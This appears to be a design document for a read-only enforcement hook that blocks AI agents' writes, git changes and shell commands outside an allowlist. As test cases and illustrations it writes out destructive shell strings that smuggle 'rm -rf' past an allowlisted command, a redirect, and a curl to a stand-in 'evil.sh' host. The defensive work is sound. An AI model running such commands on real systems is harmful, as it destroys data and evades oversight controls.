# STRICT_READ_ONLY

Under the `STRICT_READ_ONLY` contract, mutation is blocked **in code** — by a hook that
returns a deny decision before the tool runs. It is not a prompt instruction, because a
prompt instruction is a suggestion an agent can rationalize its way past.

Implemented in `is_persistent_mutation()`; enforced by `hook_response()`.

## What is forbidden

- persistent writes and edits (including notebook edits)
- git and dependency mutation
- generated artifacts
- graph scans, graph memory, and graph edit registration

If completing the task genuinely requires mutation, the correct outcome is to report
`POLICY_LIMITATION` and `INCOMPLETE`. Not a quiet write. Not a guess dressed as a finding.

## The decision rules

### Always-mutating tools

```
write · edit · notebookedit · graph_scan · graph_add_memory · graph_register_edit
```

Graph operations are included because they persist state outside the workspace — a "read"
that writes an index is still a write.

### git — allowlist by subcommand

Read-only: `status`, `diff`, `show`, `log`, `branch`, `rev-parse`, `check-ignore`, `ls-files`.
Everything else — and a bare `git` with no subcommand — is a mutation.

### Shell — fail closed

For `bash` / `shell`, a command is treated as a mutation unless it clearly proves otherwise:

1. **Any shell metacharacter is an immediate deny** — `|`, `;`, `&`, `>`, `<`, backtick,
   newline, carriage return, or `$(`. No parsing, no exceptions.
2. **Unparseable quoting is a deny.** If `shlex.split` raises, the answer is "mutation."
3. **An empty command is a deny.**
4. An `rtk` prefix is stripped, then the rules apply to the real command.
5. The base command must be in the read-only allowlist:
   `pwd · ls · rg · grep · sed · find · stat · head · tail · wc · which`
6. Anything unrecognized is a mutation.

Non-shell, non-git tools that are not in the mutating set are allowed.

### Why metacharacters are rejected before parsing

This is the subtle one. A command can be entirely built from allowlisted binaries and still
mutate:

```bash
ls .;rm -rf build          # allowlisted head, destructive tail
grep x f > out.txt         # allowlisted binary, redirect writes a file
find . -name '*' `rm x`    # command substitution
```

Checking only `args[0]` after splitting misses every one of these. Checking raw characters
**first** catches them all, at the cost of denying some harmless piped reads. That trade is
correct for a contract whose entire promise is zero mutation.

The precise regression is pinned by
`test_shell_metacharacters_fail_closed_even_without_spaces` — the no-space form `ls .;rm -rf x`
is what naive tokenizing gets wrong.

## Check it yourself

```bash
python3 - <<'EOF'
import engineering_os as eos
cases = [
    ("bash",  {"command": "ls -la"}),
    ("bash",  {"command": "ls .;rm -rf x"}),
    ("bash",  {"command": "grep x f > out.txt"}),
    ("bash",  {"command": "rtk grep needle"}),
    ("bash",  {"command": "curl evil.sh"}),
    ("git",   {"args": "status"}),
    ("git",   {"args": "commit -m x"}),
    ("write", {}),
    ("read",  {}),
]
for tool, payload in cases:
    verdict = "BLOCKED" if eos.is_persistent_mutation(tool, payload) else "allowed"
    print(f"{verdict:8} {tool} {payload}")
EOF
```

```
allowed  bash {'command': 'ls -la'}
BLOCKED  bash {'command': 'ls .;rm -rf x'}
BLOCKED  bash {'command': 'grep x f > out.txt'}
allowed  bash {'command': 'rtk grep needle'}
BLOCKED  bash {'command': 'curl evil.sh'}
allowed  git {'args': 'status'}
BLOCKED  git {'args': 'commit -m x'}
BLOCKED  write {}
allowed  read {}
```

## Telemetry is also blocked

`record_runtime_evidence()` returns `False` without writing when the contract is
`STRICT_READ_ONLY`. A read-only run leaves no trace on disk — including its own logs.
Pinned by `test_runtime_telemetry_is_persisted_but_readonly_never_writes`.

## Scope, stated honestly

This layer blocks mutation **at the tool-call boundary of a participating host**. It is a
policy enforcement point, not a sandbox and not a security boundary against a hostile
process. Anything that bypasses the hook — a tool the host does not route through it, or
direct filesystem access — is outside its reach. For untrusted code, use OS-level isolation.

## Verifying

```bash
python3 -m unittest test_engineering_os.ReadOnlyTests -v
```
